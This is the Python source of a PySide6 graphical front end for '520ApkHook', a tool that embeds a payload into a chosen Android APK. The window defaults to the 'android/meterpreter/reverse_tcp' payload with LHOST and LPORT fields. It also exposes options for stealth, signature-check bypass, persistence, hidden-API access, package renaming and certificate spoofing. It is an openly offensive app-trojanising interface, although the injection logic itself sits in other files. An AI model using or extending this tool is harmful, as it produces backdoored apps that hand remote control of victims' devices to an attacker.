#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""可选的图形界面（PySide6）。

设计原则：GUI 只是命令行的壳子——它拼出 `python main.py ...` 同样的参数，
用子进程跑同一条流水线，因此两边行为、报告、产物完全一致。
没装 PySide6 时 `--gui` 只会打印一句提示，纯命令行不受任何影响。
"""

import os
import shlex
import subprocess
import sys

from . import VERSION
from .texts import MODES

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))

KEEPALIVE = ('service', 'full', 'none')
HIDDENAPI = ('auto', 'direct', 'unsafe', 'inmemory', 'off')
CERTS = ('legacy', 'random', 'play', 'self')
SPLITS = ('', 'abi', 'density')


def _python():
    return sys.executable or 'python'


def BuildCommand(opts):
    """把界面上的选项翻译成 CLI 参数列表（与 main.py 完全一致）。"""
    cmd = [_python(), os.path.join(ROOT, 'main.py'), '-n', opts['apk']]
    if opts.get('mode'):
        cmd += ['-m', str(opts['mode'])]
    if opts.get('lhost'):
        cmd += ['--lhost', opts['lhost']]
    if opts.get('lport'):
        cmd += ['--lport', str(opts['lport'])]
    if opts.get('payload'):
        cmd += ['-p', opts['payload']]
    if opts.get('output'):
        cmd += ['-o', opts['output']]
    if opts.get('min_sdk'):
        cmd += ['--min-sdk', str(opts['min_sdk'])]
    if opts.get('label'):
        cmd += ['--label', opts['label']]
    if opts.get('rename_package'):
        cmd += ['--rename-package', opts['rename_package']]
    if opts.get('keepalive') and opts['keepalive'] != 'service':
        cmd += ['--keepalive', opts['keepalive']]
    if opts.get('hiddenapi') and opts['hiddenapi'] != 'auto':
        cmd += ['--hiddenapi', opts['hiddenapi']]
    if opts.get('cert_profile') and opts['cert_profile'] != 'legacy':
        cmd += ['--cert-profile', opts['cert_profile']]
    if opts.get('split'):
        cmd += ['--split', opts['split']]
    for flag in ('stealth', 'sig_bypass', 'analyze', 'dry_run', 'keep_workdir'):
        if opts.get(flag):
            cmd.append('--' + flag.replace('_', '-'))
    if opts.get('jobs'):
        cmd += ['--jobs', str(opts['jobs'])]
    return cmd


def Launch(args=None):
    """启动 GUI；返回进程退出码，便于 `--gui` 透传。"""
    from PySide6 import QtCore, QtGui, QtWidgets  # noqa: WPS433

    class Runner(QtCore.QThread):
        line = QtCore.Signal(str)
        finished_code = QtCore.Signal(int)

        def __init__(self, cmd, parent=None):
            super().__init__(parent)
            self.cmd = cmd
            self.proc = None

        def run(self):
            env = dict(os.environ, PYTHONIOENCODING='utf-8', PYTHONUNBUFFERED='1')
            creation = getattr(subprocess, 'CREATE_NO_WINDOW', 0)
            try:
                self.proc = subprocess.Popen(
                    self.cmd, cwd=ROOT, stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT, env=env, creationflags=creation,
                    text=True, encoding='utf-8', errors='replace', bufsize=1)
            except OSError as exc:
                self.line.emit(f'启动失败: {exc}\n')
                self.finished_code.emit(1)
                return
            for raw in self.proc.stdout:
                self.line.emit(raw.rstrip('\n'))
            self.finished_code.emit(self.proc.wait())

        def stop(self):
            if self.proc and self.proc.poll() is None:
                self.proc.terminate()

    class Window(QtWidgets.QMainWindow):
        def __init__(self):
            super().__init__()
            self.setWindowTitle(f'520ApkHook {VERSION} — 命令行之上的图形外壳')
            self.resize(980, 720)
            self.runner = None
            self._build_ui()

        # ---- UI ----
        def _build_ui(self):
            central = QtWidgets.QWidget()
            self.setCentralWidget(central)
            outer = QtWidgets.QVBoxLayout(central)

            form = QtWidgets.QGridLayout()
            form.setHorizontalSpacing(10)
            form.setVerticalSpacing(6)

            self.apk_edit = QtWidgets.QLineEdit()
            browse = QtWidgets.QPushButton('浏览…')
            browse.clicked.connect(self._pick_apk)
            form.addWidget(QtWidgets.QLabel('目标 APK'), 0, 0)
            form.addWidget(self.apk_edit, 0, 1, 1, 3)
            form.addWidget(browse, 0, 4)

            self.mode_box = QtWidgets.QComboBox()
            for key in sorted(MODES):
                self.mode_box.addItem(f'{key} — {MODES[key]}', key)
            self.mode_box.setCurrentIndex(5)
            form.addWidget(QtWidgets.QLabel('模式'), 1, 0)
            form.addWidget(self.mode_box, 1, 1)

            self.lhost_edit = QtWidgets.QLineEdit('127.0.0.1')
            self.lport_edit = QtWidgets.QLineEdit('4444')
            form.addWidget(QtWidgets.QLabel('LHOST'), 1, 2)
            form.addWidget(self.lhost_edit, 1, 3)
            form.addWidget(QtWidgets.QLabel('LPORT'), 1, 4)
            form.addWidget(self.lport_edit, 1, 5)

            self.payload_edit = QtWidgets.QLineEdit('android/meterpreter/reverse_tcp')
            form.addWidget(QtWidgets.QLabel('payload'), 2, 0)
            form.addWidget(self.payload_edit, 2, 1, 1, 5)

            self.out_edit = QtWidgets.QLineEdit()
            self.out_edit.setPlaceholderText('留空 = WorkDir/AllFinish.apk')
            form.addWidget(QtWidgets.QLabel('输出 APK'), 3, 0)
            form.addWidget(self.out_edit, 3, 1, 1, 5)

            self.label_edit = QtWidgets.QLineEdit()
            self.label_edit.setPlaceholderText('可选：改显示名')
            self.rename_edit = QtWidgets.QLineEdit()
            self.rename_edit.setPlaceholderText('可选：改包名，如 com.example.demo')
            form.addWidget(QtWidgets.QLabel('显示名'), 4, 0)
            form.addWidget(self.label_edit, 4, 1, 1, 2)
            form.addWidget(QtWidgets.QLabel('包名'), 4, 3)
            form.addWidget(self.rename_edit, 4, 4, 1, 2)

            self.keepalive_box = QtWidgets.QComboBox()
            self.keepalive_box.addItems(KEEPALIVE)
            self.hiddenapi_box = QtWidgets.QComboBox()
            self.hiddenapi_box.addItems(HIDDENAPI)
            self.cert_box = QtWidgets.QComboBox()
            self.cert_box.addItems(CERTS)
            self.split_box = QtWidgets.QComboBox()
            self.split_box.addItems(['不拆包', '按 ABI (abi)', '按密度 (density)'])

            form.addWidget(QtWidgets.QLabel('保活'), 5, 0)
            form.addWidget(self.keepalive_box, 5, 1)
            form.addWidget(QtWidgets.QLabel('隐藏 API'), 5, 2)
            form.addWidget(self.hiddenapi_box, 5, 3)
            form.addWidget(QtWidgets.QLabel('签名证书'), 5, 4)
            form.addWidget(self.cert_box, 5, 5)

            form.addWidget(QtWidgets.QLabel('拆分包'), 6, 0)
            form.addWidget(self.split_box, 6, 1)
            outer.addLayout(form)

            checks = QtWidgets.QHBoxLayout()
            self.stealth_cb = QtWidgets.QCheckBox('隐身 (--stealth)')
            self.sig_cb = QtWidgets.QCheckBox('签名校验绕过 (--sig-bypass)')
            self.analyze_cb = QtWidgets.QCheckBox('只分析 (--analyze)')
            self.dry_cb = QtWidgets.QCheckBox('演练 (--dry-run)')
            for cb in (self.stealth_cb, self.sig_cb, self.analyze_cb, self.dry_cb):
                checks.addWidget(cb)
            checks.addStretch(1)
            outer.addLayout(checks)

            self.cmd_label = QtWidgets.QLabel('')
            self.cmd_label.setWordWrap(True)
            self.cmd_label.setStyleSheet('color:#888;font-family:Consolas,monospace;')
            outer.addWidget(self.cmd_label)

            self.log = QtWidgets.QPlainTextEdit()
            self.log.setReadOnly(True)
            self.log.setStyleSheet(
                'font-family:Consolas,"Cascadia Mono",monospace;font-size:12px;'
                'background:#111;color:#ddd;')
            outer.addWidget(self.log, 1)

            buttons = QtWidgets.QHBoxLayout()
            self.start_btn = QtWidgets.QPushButton('开始')
            self.start_btn.clicked.connect(self._start)
            self.stop_btn = QtWidgets.QPushButton('中断')
            self.stop_btn.clicked.connect(self._stop)
            self.stop_btn.setEnabled(False)
            open_btn = QtWidgets.QPushButton('打开 WorkDir')
            open_btn.clicked.connect(self._open_workdir)
            copy_btn = QtWidgets.QPushButton('复制命令行')
            copy_btn.clicked.connect(self._copy_cmd)
            buttons.addWidget(self.start_btn)
            buttons.addWidget(self.stop_btn)
            buttons.addWidget(open_btn)
            buttons.addWidget(copy_btn)
            buttons.addStretch(1)
            outer.addLayout(buttons)

            self.status = self.statusBar()
            self.status.showMessage('就绪')

            for widget in (self.mode_box, self.keepalive_box, self.hiddenapi_box,
                           self.cert_box, self.split_box):
                widget.currentIndexChanged.connect(self._refresh_cmd)

        # ---- 选项 ----
        def _options(self):
            split_idx = self.split_box.currentIndex()
            return {
                'apk': self.apk_edit.text().strip(),
                'mode': self.mode_box.currentData(),
                'lhost': self.lhost_edit.text().strip(),
                'lport': self.lport_edit.text().strip(),
                'payload': self.payload_edit.text().strip(),
                'output': self.out_edit.text().strip(),
                'label': self.label_edit.text().strip(),
                'rename_package': self.rename_edit.text().strip(),
                'keepalive': self.keepalive_box.currentText(),
                'hiddenapi': self.hiddenapi_box.currentText(),
                'cert_profile': self.cert_box.currentText(),
                'split': SPLITS[split_idx],
                'stealth': self.stealth_cb.isChecked(),
                'sig_bypass': self.sig_cb.isChecked(),
                'analyze': self.analyze_cb.isChecked(),
                'dry_run': self.dry_cb.isChecked(),
            }

        def _refresh_cmd(self):
            try:
                cmd = BuildCommand(self._options())
            except Exception:  # noqa: BLE001
                return
            self.cmd_label.setText(' '.join(shlex.quote(p) for p in cmd))

        # ---- 动作 ----
        def _pick_apk(self):
            path, _ = QtWidgets.QFileDialog.getOpenFileName(
                self, '选择 APK', '', 'Android 包 (*.apk *.apks);;所有文件 (*)')
            if path:
                self.apk_edit.setText(path)
                self._refresh_cmd()

        def _start(self):
            opts = self._options()
            if not opts['apk']:
                QtWidgets.QMessageBox.warning(self, '缺少目标', '先选一个 APK。')
                return
            cmd = BuildCommand(opts)
            self.log.clear()
            self.log.appendPlainText('$ ' + ' '.join(shlex.quote(p) for p in cmd) + '\n')
            self.runner = Runner(cmd, self)
            self.runner.line.connect(self.log.appendPlainText)
            self.runner.finished_code.connect(self._done)
            self.runner.start()
            self.start_btn.setEnabled(False)
            self.stop_btn.setEnabled(True)
            self.status.showMessage('运行中…')

        def _stop(self):
            if self.runner:
                self.runner.stop()
                self.status.showMessage('已请求中断')

        def _done(self, code):
            self.start_btn.setEnabled(True)
            self.stop_btn.setEnabled(False)
            self.status.showMessage('完成' if code == 0 else f'结束，退出码 {code}')
            self.log.appendPlainText(f'\n[退出码 {code}]')

        def _open_workdir(self):
            path = os.path.join(ROOT, 'WorkDir')
            if not os.path.isdir(path):
                QtWidgets.QMessageBox.information(self, '还没有产物', 'WorkDir 尚未生成。')
                return
            QtGui.QDesktopServices.openUrl(QtCore.QUrl.fromLocalFile(path))

        def _copy_cmd(self):
            QtWidgets.QApplication.clipboard().setText(self.cmd_label.text())
            self.status.showMessage('命令行已复制')

    app = QtWidgets.QApplication.instance() or QtWidgets.QApplication(sys.argv[:1])
    window = Window()
    if args is not None and getattr(args, 'normal_apk', None):
        window.apk_edit.setText(args.normal_apk)
        window._refresh_cmd()
    window.show()
    return app.exec()
